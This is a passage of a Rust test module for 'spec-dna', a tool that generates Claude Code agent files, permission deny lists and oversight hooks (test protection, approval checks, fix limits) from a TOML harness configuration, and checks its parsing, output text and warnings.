            Some("spec-dna hook fix-limit --limit 3 --blocked='' 2>/dev/null || true")
        );
        // `spec-dna` becomes the names of the agents that the configuration writes.
        let h = card_on("card-agents = [\"spec-dna\", \"builder\", \"verifier\"]\n");
        assert_eq!(
            command_of(&h, "subagent-card").as_deref(),
            Some(
                "spec-dna hook subagent-card --agent=fallback-advisor --agent=verifier --agent=Explore --agent=general-purpose --agent=builder 2>/dev/null || true"
            )
        );
        assert_eq!(
            command_of(&h, "return-state"),
            command_of(&h, "subagent-card").map(|c| c.replace("subagent-card", "return-state"))
        );
        // A role that is off writes no file, so its name is not a name.
        let h = card_on(
            "card-agents = [\"spec-dna\"]\n[harness.roles]\nverifier = { claude-code = \"none\" }\n",
        );
        assert!(!h.card_agent_names().contains(&"verifier".to_string()));
        // The key without the card writes no entry.
        let h = parse("level = \"lean\"\ncard-agents = [\"spec-dna\"]\n").unwrap();
        assert_eq!(command_of(&h, "subagent-card"), None);
    }

    #[test]
    fn explore_grows_by_the_sentence_on_outline_except_in_lite() {
        let def = AGENT_DEFS
            .iter()
            .find(|d| d.role == Role::Researcher)
            .unwrap();
        let lite = harness_text::agent_body(def.role, Profile::Lite, def.body);
        for profile in [Profile::Standard, Profile::Strict] {
            let body = harness_text::agent_body(def.role, profile, def.body);
            assert_eq!(body.len(), lite.len() + 105, "{profile:?}");
            assert!(body.contains("`spec-dna outline <file>`"), "{body}");
        }
        assert!(!lite.contains("outline"), "{lite}");
    }

    /// All files of a clean install of the configuration.
    fn installed(h: &Harness) -> Vec<(String, String)> {
        let mut v = files(h);
        v.push((CLAUDE.into(), upsert_claude("", h)));
        let p = plan(&v, None, h, Mode::Reconfigure).unwrap();
        let s = p.changes.iter().find(|c| c.path == SETTINGS).unwrap();
        v.push((SETTINGS.into(), s.text.clone()));
        v
    }

    fn codes(d: &[Diag]) -> Vec<&'static str> {
        d.iter().map(|d| d.code.code()).collect()
    }

    #[test]
    fn parses_the_defaults_and_every_key() {
        let h = parse("level = \"lean\"").unwrap();
        assert_eq!(h, lean());
        assert_eq!(h.context_meter, vec![300_000, 600_000]);
        assert_eq!(h.efforts, vec![("sonnet".to_string(), Effort::High)]);
        let h = parse(
            r#"level = "full"
deny = ["NotebookEdit", "NotebookEdit"]
context-meter = []
subagent-meter = 0
fanout-cap = 4
[harness.roles]
orchestrator = { claude-code = "opus[1m]", effort = "high", fallback = ["sonnet"] }
advisor = { claude-code = "none" }
verifier = { claude-code = "inherit", effort = "inherit" }
helper = { claude-code = "inherit" }
[harness.efforts]
opus = "xhigh"
"#,
        )
        .unwrap();
        assert_eq!(h.deny, vec!["NotebookEdit".to_string()]);
        assert!(h.context_meter.is_empty());
        assert_eq!(h.fanout_cap, 4);
        assert_eq!(
            h.cfg(Role::Orchestrator).model,
            Model::Id("opus[1m]".into())
        );
        assert_eq!(
            h.cfg(Role::Orchestrator).fallback,
            vec!["sonnet".to_string()]
        );
        assert!(!h.on(Role::Advisor));
        assert_eq!(h.cfg(Role::Verifier).model, Model::Inherit);
        assert_eq!(h.cfg(Role::Researcher).model, Model::Id("haiku".into()));
        assert_eq!(h.efforts, vec![("opus".to_string(), Effort::XHigh)]);
        assert!(!h.context_hook_on() && h.fanout_hook_on());
    }

    #[test]
    fn rejects_each_bad_value() {
        let cases: [(&str, &str); 27] = [
            ("", "`harness.level` is required"),
            ("level = \"max\"", "must be \"none\""),
            ("level = 1", "must be a string"),
            (
                "level = \"lean\"\nunknown = 1",
                "unknown key `harness.unknown`",
            ),
            ("level = \"lean\"\ndeny = [\"a b\"]", "`harness.deny`"),
            ("level = \"lean\"\ncontext-meter = [0]", "positive integers"),
            ("level = \"lean\"\ncontext-meter = [5, 5]", "ascending"),
            ("level = \"lean\"\ncontext-meter = [9, 5]", "ascending"),
            ("level = \"lean\"\nfanout-cap = -1", "non-negative"),
            (
                "level = \"lean\"\n[harness.roles]\nimplementer = {}",
                "`harness.roles.implementer`: the role is in level full",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nboss = {}",
                "unknown role",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nverifier = 1",
                "must be a table",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nverifier = { codex = \"x\" }",
                "unknown key `harness.roles.verifier.codex`",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nhelper = { effort = \"high\" }",
                "unknown key `harness.roles.helper.effort`",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nverifier = { claude-code = \"a b\" }",
                "no spaces",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nverifier = { effort = \"huge\" }",
                "`harness.roles.verifier.effort` must be",
            ),
            (
                "level = \"lean\"\n[harness.roles]\norchestrator = { claude-code = \"none\" }",
                "cannot be \"none\"",
            ),
            (
                "level = \"lean\"\n[harness.roles]\norchestrator = { effort = \"max\" }",
                "cannot be \"max\"",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nadvisor = { claude-code = \"haiku\" }",
                "cannot be \"haiku\"",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nadvisor = { claude-code = \"inherit\" }",
                "cannot be \"inherit\"",
            ),
            (
                "level = \"lean\"\n[harness.roles]\norchestrator = { fallback = [\"none\"] }",
                "cannot hold",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nacceptor = { advisor = \"no\" }",
                "`harness.roles.acceptor.advisor` must be true or false",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nverifier = { advisor = false }",
                "unknown key `harness.roles.verifier.advisor`",
            ),
            (
                "level = \"lean\"\n[harness.efforts]\nsonnet = \"max\"",
                "`harness.efforts.sonnet` must be",
            ),
            (
                "level = \"lean\"\n[harness.roles]\nadvisor = { claude-code = \"claude-haiku-4-5\" }",
                "cannot be \"claude-haiku-4-5\"",
            ),
            (
                "level = \"lean\"\ndeny = [\"Read\", \"Bash\"]",
                "removes each tool of the agent `fallback-advisor`",
            ),
            (
                "level = \"full\"\ndeny = [\"Read\", \"Grep\", \"Glob\", \"Bash\", \"WebFetch\", \"WebSearch\"]\n[harness.roles]\nadvisor = { agent = \"none\" }\nverifier = { claude-code = \"none\" }",
                "removes each tool of the agent `Explore`",
            ),
        ];
        for (src, want) in cases {
            let e = parse(src).unwrap_err();
            assert!(e.contains(want), "{src:?}: {e}");
        }
        // An agent that is off needs no tool. The advisor can be haiku in its agent.
        parse("level = \"lean\"\ndeny = [\"Read\", \"Bash\"]\n[harness.roles]\nadvisor = { agent = \"none\" }\nverifier = { claude-code = \"none\" }").unwrap();
        parse("level = \"none\"\ndeny = [\"Read\", \"Bash\"]").unwrap();
        parse("level = \"lean\"\n[harness.roles]\nadvisor = { agent = \"haiku\" }").unwrap();
        // With level none the roles are not checked against the level.
        let h = parse("level = \"none\"\n[harness.roles]\nimplementer = {}").unwrap();
        assert_eq!(h.level, Level::None);
        assert!(!h.on(Role::Orchestrator));
    }

    #[test]
    fn config_parse_reads_the_harness_table() {
        let base = "spec-dna = \"0.1.0\"\n[[roots]]\npath = \"docs\"\n";
        assert!(
            crate::config::Config::parse(base)
                .unwrap()
                .harness
                .is_none()
        );
        let c =
            crate::config::Config::parse(&format!("{base}[harness]\nlevel = \"full\"\n")).unwrap();
        // `Config::parse` also sets the test globs and the folders of the
        // `intent` layer.
        let mut want = full();
        want.tests = crate::config::DEFAULT_TEST_GLOBS
            .map(str::to_string)
            .to_vec();
        want.intent_dirs = vec!["docs/intent".to_string()];
        assert_eq!(c.harness, Some(want));
        let e =
            crate::config::Config::parse(&format!("{base}[harness]\nlevel = \"x\"\n")).unwrap_err();
        assert!(e.contains("harness.level"), "{e}");
    }

    #[test]
    fn the_protect_hook_command_and_its_conditions() {
        let mut h = lean();
        h.tests = vec!["t/**".into(), "**/it's_*.rs".into()];
        // Off by default.
        assert!(!h.protect_hook_on());
        h.protect_tests = Protect::FixBranches;
        assert!(h.protect_hook_on());
        assert_eq!(
            protect_command(&h),
            "spec-dna hook protect-tests --mode fix-branches --test 't/**' --test '**/it'\\''s_*.rs' 2>/dev/null || true"
        );
        h.protect_tests = Protect::Always;
        assert!(protect_command(&h).contains("--mode always "));
        // No glob, level none and `off` give no handler.
        let command = |h: &Harness| {
            wants(h).into_iter().find_map(|w| match w {
                Want::Hook {
                    name: PROTECT_HOOK,
                    matcher,
                    event,
                    command,
                } => {
                    assert_eq!((event, matcher), ("PreToolUse", "Edit|Write"));
                    Some(command)
                }
                _ => None,
            })
        };
        assert!(command(&h).unwrap().is_some());
        let mut none = h.clone();
        none.tests.clear();
        assert_eq!(command(&none), Some(None));
        let mut none = h.clone();
        none.level = Level::None;
        assert_eq!(command(&none), Some(None));
        let mut none = h.clone();
        none.protect_tests = Protect::Off;
        assert_eq!(command(&none), Some(None));
        // The team page names the hook and the version that has it.
        let page = team_page(&h);
        assert!(page.contains("`protect-tests` asks the person"), "{page}");
        assert!(page.contains("It asks on each branch."), "{page}");
        assert!(page.contains("spec-dna 0.6.0 or later"), "{page}");
        h.protect_tests = Protect::FixBranches;
        assert!(team_page(&h).contains("starts with `fix/`"));
        h.protect_tests = Protect::Off;
        assert!(team_page(&h).contains("spec-dna 0.5.0 or later"));
        assert!(!team_page(&h).contains("protect-tests"));
    }

    #[test]
    fn the_approvals_hook_command_and_its_conditions() {
        let mut h = lean();
        h.intent_dirs = vec!["docs/intent".into(), "it's/intent".into()];
        // Off with no key, and with `false`.
        assert!(!h.approvals_hook_on());
        h.protect_approvals = Some(false);
        assert!(!h.approvals_hook_on());
        h.protect_approvals = Some(true);
        assert!(h.approvals_hook_on());
        assert_eq!(
            approvals_command(&h),
            "spec-dna hook protect-approvals --intent 'docs/intent' --intent 'it'\\''s/intent' 2>/dev/null || true"
        );
        assert_eq!(hooks_version(&h), "0.7.0");
        let command = |h: &Harness| {
            wants(h).into_iter().find_map(|w| match w {
                Want::Hook {
                    name: APPROVALS_HOOK,
                    matcher,
                    event,
                    command,
                } => {
                    assert_eq!((event, matcher), ("PreToolUse", "Bash"));
                    Some(command)
                }
                _ => None,
            })
        };
        assert!(command(&h).unwrap().is_some());
        // No folder of the `intent` layer, and level none, give no handler.
        let mut none = h.clone();
        none.intent_dirs.clear();
        assert_eq!(command(&none), Some(None));
        let mut none = h.clone();
        none.level = Level::None;
        assert_eq!(command(&none), Some(None));
        assert!(team_page(&h).contains("`protect-approvals` denies a call"));
        assert!(!team_page(&none).contains("protect-approvals"));
    }

    #[test]
    fn the_entries_of_the_report_hooks_and_their_version() {
        let mut h = lean();
        h.intent_dirs = vec!["docs/intent".into(), "it's/intent".into()];
        // Each entry as (event, matcher, command), in the order of the table.
        let entries = |h: &Harness| -> Vec<(&str, &str, Option<String>)> {
            wants(h)
                .into_iter()
                .filter_map(|w| match w {
                    Want::Hook {
                        event,
                        matcher,
                        name,
                        command,
                    } if ["subagent-card", "return-state", "fix-limit"].contains(&name) => {
                        Some((event, matcher, command))
                    }
                    _ => None,
                })
                .collect()
        };
        let off = entries(&h);
        assert_eq!(off.len(), 4, "{off:?}");
        assert!(off.iter().all(|e| e.2.is_none()), "{off:?}");
        h.subagent_card = Some(true);
        h.fix_limit = Some(4);
        let fix = "spec-dna hook fix-limit --limit 4 --intent 'docs/intent' --intent 'it'\\''s/intent' 2>/dev/null || true";
        let want = [
            (
                "SubagentStart",
                ".+",
                "spec-dna hook subagent-card 2>/dev/null || true",
            ),
            (
                "SubagentStop",
                ".+",
                "spec-dna hook return-state 2>/dev/null || true",
            ),
            ("PostToolUseFailure", "Bash", fix),
            ("PostToolUse", "Bash|Edit|Write", fix),
        ];
        let got = entries(&h);
        let got: Vec<(&str, &str, &str)> = got
            .iter()
            .map(|e| (e.0, e.1, e.2.as_deref().unwrap_or("")))
            .collect();
        assert_eq!(got, want);
        // With no folder of the `intent` layer, the hook still counts.
        h.intent_dirs.clear();
        assert_eq!(
            entries(&h)[2].2.as_deref(),
            Some("spec-dna hook fix-limit --limit 4 2>/dev/null || true")
        );
        // The first version with the 3 hooks, with either key on.
        assert_eq!(hooks_version(&h), "0.8.1");
        h.protect_approvals = Some(true);
        h.intent_dirs = vec!["docs/intent".into()];
        for (card, limit) in [(Some(true), Some(0)), (Some(false), Some(1))] {
            (h.subagent_card, h.fix_limit) = (card, limit);
            assert_eq!(hooks_version(&h), "0.8.1", "{card:?} {limit:?}");
        }
        (h.subagent_card, h.fix_limit) = (Some(false), Some(0));
        assert_eq!(hooks_version(&h), "0.7.0");
        // Level `none` writes no handler.
        (h.subagent_card, h.fix_limit) = (Some(true), Some(3));
        h.level = Level::None;
        assert!(entries(&h).iter().all(|e| e.2.is_none()));
    }

    #[test]
    fn the_harness_gets_the_test_globs_of_evidence() {
        let base = "spec-dna = \"0.1.0\"\n[[roots]]\npath = \"docs\"\n";
        let tests = |extra: &str| {
            crate::config::Config::parse(&format!("{base}{extra}[harness]\nlevel = \"lean\"\n"))
                .unwrap()
                .harness
                .unwrap()
                .tests
        };
        assert_eq!(
            tests("[evidence]\ntests = [\"t/**\", \"**/*_t.*\"]\n"),
            ["t/**", "**/*_t.*"]
        );
        assert!(tests("[evidence]\ntests = []\n").is_empty());
        assert_eq!(tests("").len(), crate::config::DEFAULT_TEST_GLOBS.len());
    }

    #[test]
    fn the_new_keys_have_defaults_and_an_order() {
        let h = parse("level = \"lean\"").unwrap();
        assert!(h.skills.is_empty() && !h.review_md && h.protect_tests == Protect::Off);
        // The list is in the order of `Skill`, not the order of the file.
        let h = parse("level = \"full\"\nskills = [\"review\", \"brainstorm\", \"write-plan\"]")
            .unwrap();
        assert_eq!(
            h.skills,
            [Skill::Brainstorm, Skill::WritePlan, Skill::Review]
        );
        assert_eq!(
            Skill::Specify.path(),
            ".claude/skills/spec-dna-specify/SKILL.md"
        );
        let text = h.toml_section();
        assert!(
            text.contains(
                "fanout-cap = 10\nskills = [\"brainstorm\", \"write-plan\", \"review\"]\nreview-md = false\nprotect-tests = \"off\"\n\n[harness.roles]"
            ),
            "{text}"
        );
        // Level `none` writes no key but `level`.
        assert_eq!(
            Harness::new(Level::None).toml_section(),
            "[harness]\nlevel = \"none\"\n"
        );
    }

    #[test]
    fn the_keys_of_the_report_hooks_parse_and_turn_the_hooks_on() {
        // No key: off, and no line in the section.
        let h = parse("level = \"lean\"").unwrap();
        assert_eq!((h.subagent_card, h.fix_limit), (None, None));
        assert!(!h.card_hook_on() && !h.fix_hook_on());
        let text = h.toml_section();
        assert!(
            !text.contains("subagent-card") && !text.contains("fix-limit"),
            "{text}"
        );
        let on = parse("level = \"lean\"\nsubagent-card = true\nfix-limit = 3").unwrap();
        assert_eq!((on.subagent_card, on.fix_limit), (Some(true), Some(3)));
        assert!(on.card_hook_on() && on.fix_hook_on());
        // A key that is off stays in the section.
        let off = parse("level = \"lean\"\nsubagent-card = false\nfix-limit = 0").unwrap();
        assert_eq!((off.subagent_card, off.fix_limit), (Some(false), Some(0)));
        assert!(!off.card_hook_on() && !off.fix_hook_on());
        // Level `none` writes no hook.
        let none = parse("level = \"none\"\nsubagent-card = true\nfix-limit = 3").unwrap();
        assert!(!none.card_hook_on() && !none.fix_hook_on());
        // A wrong type names the key.
        for (extra, want) in [
            (
                "subagent-card = \"yes\"",
                "`harness.subagent-card` must be true or false",
            ),
            (
                "fix-limit = true",
                "`harness.fix-limit` must be a non-negative integer",
            ),
            (
                "fix-limit = -1",
                "`harness.fix-limit` must be a non-negative integer",
            ),
        ] {
            assert_eq!(
                parse(&format!("level = \"lean\"\n{extra}")).unwrap_err(),
                want,
                "{extra}"
            );
        }
        // A table of 0.8.0 renders the bytes of 0.8.0.
        assert!(
            parse("level = \"lean\"")
                .unwrap()
                .toml_section()
                .contains("protect-tests = \"off\"\n\n[harness.roles]")
        );
        assert!(
            on.toml_section().contains(
                "protect-tests = \"off\"\nsubagent-card = true\nfix-limit = 3\n\n[harness.roles]"
            ),
            "{}",
            on.toml_section()
        );
    }

    #[test]
    fn writes_doc_names_the_files_of_the_new_keys() {
        let mut h = parse("level = \"lean\"\nskills = [\"specify\"]\nreview-md = true").unwrap();
        assert!(h.writes_doc("REVIEW.md"));
        assert!(h.writes_doc(".claude/skills/spec-dna-specify/SKILL.md"));
        assert!(!h.writes_doc(".claude/skills/spec-dna-write-plan/SKILL.md"));
        assert!(!h.writes_doc(".claude/skills/spec-dna/SKILL.md"));
        h.level = Level::None;
        assert!(!h.writes_doc("REVIEW.md"));
    }

    /// A `lean` configuration with the skill `review`, so it has the role
    /// `acceptor`, and the key `advisor` as given.
    fn with_advisor(advisor: Option<bool>) -> Harness {
        let mut h = lean();
        h.skills = vec![Skill::Review];
        h.cfg_mut(Role::Acceptor).advisor = advisor;
        h
    }

    #[test]
    fn toml_section_round_trips() {
        for h in [
            lean(),
            full(),
            Harness::new(Level::None),
            {
                let mut h = full();
                h.deny = vec!["NotebookEdit".into()];
                h.context_meter.clear();
                h.cfg_mut(Role::Verifier).model = Model::None;
                h.cfg_mut(Role::Advisor).agent = Model::None;
                h.cfg_mut(Role::Orchestrator).fallback.clear();
                h.efforts.clear();
                h
            },
            {
                let mut h = full();
                h.skills = Skill::ALL.to_vec();
                h.review_md = true;
                h.protect_tests = Protect::Always;
                h
            },
            {
                let mut h = lean();
                h.skills = vec![Skill::WritePlan];
                h.protect_tests = Protect::FixBranches;
                h
            },
            // The keys of the 3 hooks of 0.8.1: both on, and both off.
            {
                let mut h = lean();
                h.subagent_card = Some(true);
                h.fix_limit = Some(3);
                h
            },
            {
                let mut h = full();
                h.subagent_card = Some(false);
                h.fix_limit = Some(0);
                h
            },
            // The key `advisor` of the acceptor: absent, true and false (D81).
            with_advisor(None),
            with_advisor(Some(true)),
            with_advisor(Some(false)),
            {
                // A kept entry keeps its `advisor`.
                let mut h = with_advisor(Some(true));
                h.skills.clear();
                h.cfg_mut(Role::Acceptor).model = Model::Id("sonnet".into());
                h
            },
        ] {
            let text = h.toml_section();
            let t: toml::Table = text.parse().unwrap_or_else(|e| panic!("{e}\n{text}"));
            assert_eq!(Harness::parse(&t["harness"]).unwrap(), h, "{text}");
        }
    }

    #[test]
    fn the_acceptor_advisor_is_the_key_or_the_default_of_the_profile() {
        // No key: false in `standard`, true in `strict` (D81 item 2).
        for (profile, want) in [(Profile::Standard, false), (Profile::Strict, true)] {
            let mut h = with_advisor(None);
            h.profile = profile;
            assert_eq!(h.acceptor_advisor(), want, "{profile:?}");
            // A key of the file wins in each profile.
            for value in [true, false] {
                h.cfg_mut(Role::Acceptor).advisor = Some(value);
                assert_eq!(h.acceptor_advisor(), value, "{profile:?}");
            }
        }
    }

    #[test]
    fn the_line_of_the_acceptor_is_in_the_file_only_with_advisor_false() {
        assert_eq!(harness_text::ACCEPTOR_NO_ADVISOR.len(), 141);
        let acceptor = |h: &Harness| {
            files(h)
                .into_iter()
                .find(|(p, _)| p == ".claude/agents/acceptor.md")
                .map(|(_, t)| t)
                .unwrap()
        };
        let line = harness_text::ACCEPTOR_NO_ADVISOR;
        let false_text = acceptor(&with_advisor(Some(false)));
        let true_text = acceptor(&with_advisor(Some(true)));
        assert_eq!(false_text.matches(line).count(), 1, "{false_text}");
        assert_eq!(true_text.matches(line).count(), 0, "{true_text}");
        // The line comes after the end of the steps and before the scratch rules.
        let end = false_text.find("Do not fix it.\n\n").unwrap();
        let at = false_text.find(line).unwrap();
        let scratch = false_text.find("Scratch folder:").unwrap();
        assert!(end < at && at < scratch, "{false_text}");
        assert_eq!(&false_text[at + line.len()..][..2], "\n\n");
        // No key: the text of the profile.
        let mut h = with_advisor(None);
        assert_eq!(acceptor(&h), false_text, "standard");
        h.profile = Profile::Strict;
        assert_eq!(acceptor(&h), true_text, "strict");
    }

    #[test]
    fn the_key_advisor_alone_keeps_no_entry_where_the_role_is_off() {
        // `lite` has no role `acceptor`. The key `advisor` alone writes no entry.
        let mut h = with_advisor(Some(true));
        h.profile = Profile::Lite;
        assert!(
            !h.toml_section().contains("acceptor"),
            "{}",
            h.toml_section()
        );
        // The skill `review` is off: the same.
        let mut h = with_advisor(Some(false));
        h.skills.clear();
        assert!(
            !h.toml_section().contains("acceptor"),
            "{}",
            h.toml_section()
        );
        // A model or an effort of a person keeps the entry with its key.
        let mut h = with_advisor(Some(true));
        h.profile = Profile::Lite;
        h.cfg_mut(Role::Acceptor).effort = Effort::Low;
        assert!(
            h.toml_section().contains(
                "acceptor = { claude-code = \"opus\", effort = \"low\", advisor = true }\n"
            ),
            "{}",
            h.toml_section()
        );
        // No key: no `advisor` in the entry.
        let h = with_advisor(None);
        assert!(
            h.toml_section()
                .contains("acceptor = { claude-code = \"opus\", effort = \"high\" }\n"),
            "{}",
            h.toml_section()
        );
    }

    #[test]
    fn warns_when_the_advisor_ranks_below_the_main_model() {
        assert!(lean().warnings().is_empty());
        let mut h = lean();
        h.cfg_mut(Role::Advisor).model = Model::Id("sonnet".into());
        let w = h.warnings();
        assert_eq!(w.len(), 1);
        assert!(w[0].contains("ranks below"), "{w:?}");
        h.cfg_mut(Role::Advisor).model = Model::Id("my-model".into());
        assert!(h.warnings().is_empty(), "an unknown model has no rank");
        let mut h = lean();
        h.cfg_mut(Role::Orchestrator).model = Model::Id("opus[1m]".into());
        let w = h.warnings();
        assert_eq!(w.len(), 1);
        assert!(
            w[0].contains("effort of the main model is not written"),
            "{w:?}"
        );
        assert!(Harness::new(Level::None).warnings().is_empty());
    }

    #[test]
    fn warns_when_the_advisor_is_on_and_no_change_has_a_class() {
        let mut h = lean();
        h.no_change_class = true;
        let w = h.warnings();
        assert_eq!(w.len(), 1, "{w:?}");
        assert!(w[0].starts_with("the advisor is on"), "{w:?}");
        h.cfg_mut(Role::Advisor).model = Model::None;
        assert!(h.warnings().is_empty(), "{:?}", h.warnings());
    }

    #[test]
    fn warns_when_the_efforts_table_names_the_main_model() {
        // The default table names sonnet. The main model opus is not in it.
        assert!(lean().warnings().is_empty());
        let mut h = lean();
        h.cfg_mut(Role::Orchestrator).model = Model::Id("sonnet".into());
        let w = h.warnings();
        assert_eq!(w.len(), 1, "{w:?}");
        assert!(
            w[0].contains("[harness.efforts]") && w[0].contains("effort of the orchestrator"),
            "{w:?}"
        );
        // Without an effort of its own, the orchestrator uses the table.
        h.cfg_mut(Role::Orchestrator).effort = Effort::Inherit;
        assert!(h.warnings().is_empty(), "{:?}", h.warnings());
        h.cfg_mut(Role::Orchestrator).effort = Effort::High;
        h.efforts.clear();
        assert!(h.warnings().is_empty());
    }

    #[test]
    fn a_deny_rule_for_a_whole_tool_is_a_deny_of_the_tool() {
        let deny = |d: &[&str]| d.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert!(denies(&deny(&["Bash"]), "Bash"));
        assert!(denies(&deny(&["Bash(*)"]), "Bash"));
        assert!(denies(&deny(&["Bash(**)"]), "Bash"));
        assert!(!denies(&deny(&["Bash(rm:*)"]), "Bash"));
        assert!(!denies(&deny(&["BashX(*)"]), "Bash"));
        assert!(is_haiku("Claude-HAIKU-4-5") && !is_haiku("opus"));
    }

    #[test]
    fn the_claude_line_finder_reads_a_marker_anywhere_in_a_line() {
        let line = claude_line(&lean()).unwrap();
        let text = format!("# Rules\n\n{line} tail\n");
        let l = find_line(&text).unwrap();
        assert!(l.edited());
        assert_eq!(l.tail, " tail");
        assert!(!find_line(&format!("{line}\n")).unwrap().edited());
        // Two lines: init keeps the first and drops an intact copy.
        let two = format!("{line}\n\n{line}\n");
        assert_eq!(find_lines(&two).len(), 2);
        assert_eq!(upsert_claude(&two, &lean()), format!("{line}\n"));
        assert!(remove_claude_line(&two).trim().is_empty());
        // An edited copy stays.
        let edited = format!("{line}\n{line} tail\n");
        assert_eq!(upsert_claude(&edited, &lean()), edited);
    }

    #[test]
    fn model_ids() {
        assert_eq!(model_id("opus").as_deref(), Some("claude-opus-5-5"));
        assert_eq!(model_id("fable").as_deref(), Some("claude-fable-5-2"));
        assert_eq!(model_id("claude-x-1").as_deref(), Some("claude-x-1"));
        for m in ["opus[1m]", "opusplan", "default", "best"] {
            assert_eq!(model_id(m), None, "{m}");
        }
    }

    #[test]
    fn agent_file_has_the_frontmatter_the_body_and_the_marker() {
        let f = files(&lean());
        let (path, text) = f.iter().find(|f| f.0.ends_with("verifier.md")).unwrap();
        assert_eq!(path, ".claude/agents/verifier.md");
        assert!(
            text.starts_with(
                "---\nname: verifier\ndescription: Verifies finished work independently"
            )
        );
        assert!(
            text.contains("\nmodel: opus\neffort: high\ntools: Read, Bash\n---\n\nYou verify work")
        );
        let last = text.lines().last().unwrap();
        assert!(
            last.starts_with(&format!("{OPEN}{VERSION} h:")) && last.ends_with(" -->"),
            "{last}"
        );
        assert!(text.ends_with(" -->\n"));
        let m = file_marker(text).unwrap();
        assert_eq!(m.hash, hex(&hash_normalized(m.before)));
        // The advisor file takes the agent model. Explore omits CLAUDE.md.
        let adv = &f
            .iter()
            .find(|f| f.0.ends_with("fallback-advisor.md"))
            .unwrap()
            .1;
        assert!(
            adv.contains("\nmodel: opus\neffort: xhigh\ntools: Read, Bash\n---"),
            "{adv}"
        );
        let ex = &f.iter().find(|f| f.0.ends_with("Explore.md")).unwrap().1;
        assert!(
            ex.contains(
                "\ntools: Read, Grep, Glob, Bash, WebFetch, WebSearch\nomitClaudeMd: true\n---"
            ),
            "{ex}"
        );
        // Lean has no writer. Full has both.
        assert_eq!(f.len(), 4, "3 agent files and the team page");
        assert_eq!(files(&full()).len(), 6);
        // Texts have one-line descriptions without ": ".
        for def in &AGENT_DEFS {
            assert!(
                !def.description.contains('\n') && !def.description.contains(": "),
                "{}",
                def.name
            );
        }
    }

    #[test]
    fn agent_file_follows_the_configuration() {
        let mut h = full();
        h.deny = vec!["Bash".into(), "WebSearch".into()];
        h.cfg_mut(Role::Verifier).model = Model::Inherit;
        h.cfg_mut(Role::Verifier).effort = Effort::Inherit;
        h.cfg_mut(Role::Implementer).model = Model::None;
        h.cfg_mut(Role::Advisor).agent = Model::None;
        let f = files(&h);
        let names: Vec<&str> = f.iter().map(|f| f.0.as_str()).collect();
        assert_eq!(
            names,
            [
                ".claude/agents/verifier.md",
                ".claude/agents/Explore.md",
                ".claude/agents/code-simplifier.md",
                ".claude/agents/model-team.md"
            ]
        );
        let c = &f[0].1;
        assert!(c.contains("\nmodel: inherit\ntools: Read\n---"), "{c}");
        assert!(f[1].1.contains("tools: Read, Grep, Glob, WebFetch\n"));
        assert!(generated_files(&Harness::new(Level::None)).is_empty());
    }

    #[test]
    fn team_page_lists_the_roles_and_stays_small() {
        let page = &files(&full()).last().unwrap().1.clone();
        assert!(page.starts_with("# Model team\n"));
        for want in [
            "| orchestrator | `model` in `.claude/settings.json` | opus | xhigh |",
            "| advisor | `advisorModel` in `.claude/settings.json` | fable | - |",
            "| advisor fallback | `.claude/agents/fallback-advisor.md` | opus | xhigh |",
            "| verifier | `.claude/agents/verifier.md` | opus | high |",
            "| code-simplifier | `.claude/agents/code-simplifier.md` | sonnet | high |",
            "| helper | `env.CLAUDE_CODE_SUBAGENT_MODEL` | haiku | - |",
            "## Outage",
            "## No access to the advisor model",
            "Run `/model fable` once",
            "## Precedence",
            "## Reload",
            "## Hooks",
            "spec-dna 0.5.0 or later",
            "## Check after a restart",
            "spec-dna init --reconfigure",
        ] {
            assert!(page.contains(want), "{want}\n{page}");
        }
        assert!(has_marker(page));
        assert!(page.len() < 3 * 1024, "{} bytes", page.len());
        let mut h = lean();
        h.cfg_mut(Role::Advisor).model = Model::None;
        h.context_meter.clear();
        h.subagent_meter = 0;
        h.fanout_cap = 0;
        let page = files(&h).pop().unwrap().1;
        assert!(
            !page.contains("## Advisor")
                && !page.contains("## Hooks")
                && !page.contains("fallback-advisor")
        );
    }

    #[test]
    fn the_check_list_names_the_advisor_only_where_it_is_on() {
        // The list of 0.8.0, and the list of a team with no advisor.
        const WITH: &str = "\n## Check after a restart\n\n1. Read the header. It shows the main model.\n2. Run `/advisor`. It shows the advisor.\n3. Type `@`. The list shows the agents.\n4. Run `/tasks`. It lists the running agents.\n5. When Claude consults the advisor, an `Advising` line shows. Press `Ctrl+O` to read the advice.\n6. Run `/usage`. It shows the cost of each model.\n\nGenerated by spec-dna.";
        const WITHOUT: &str = "\n## Check after a restart\n\n1. Read the header. It shows the main model.\n2. Type `@`. The list shows the agents.\n3. Run `/tasks`. It lists the running agents.\n4. Run `/usage`. It shows the cost of each model.\n\nGenerated by spec-dna.";
        let page = |h: &Harness| files(h).pop().unwrap().1;
        let mut h = lean();
        assert!(page(&h).contains(WITH), "{}", page(&h));
        h.cfg_mut(Role::Advisor).model = Model::None;
        assert!(page(&h).contains(WITHOUT), "{}", page(&h));
        // `lite` with no advisor has no step on it either (ADR 0032). With the
        // advisor, its page keeps the list of 0.7.1.
        h.profile = Profile::Lite;
        assert!(page(&h).contains(WITHOUT), "{}", page(&h));
        h.cfg_mut(Role::Advisor).model = Model::Id("fable".into());
        assert!(page(&h).contains(WITH), "{}", page(&h));
    }

    #[test]
    fn claude_line_follows_the_roles() {
        let line = claude_line(&lean()).unwrap();
        assert!(!line.contains('\n'));
        assert!(line.starts_with("Model team: opus builds. The advisor (fable) gives advice and writes no code. `verifier` (opus) tests finished work. `Explore` (haiku) searches. Consult the advisor"), "{line}");
        // `upgrade` finds a file of the older rule by this text.
        assert!(line.contains(crate::upgrade::ADVISOR_RULE), "{line}");
        assert!(
            team_page(&lean()).contains(crate::upgrade::ADVISOR_RULE),
            "the team page names the rule"
        );
        // The advisor is for a `higher-risk` change only, as a rule of text.
        assert!(
            line.contains("Consult the advisor only in a change of class `higher-risk` (the `class` of its `intent.md`): before you choose an approach, before you say that a task is done, and when the same error occurs twice. In other work, do not consult it. This rule is text: no gate checks it. Each consult sends the whole context at the advisor price, so consult before the context grows large. If the advisor tool"),
            "{line}"
        );
        assert!(line.contains(
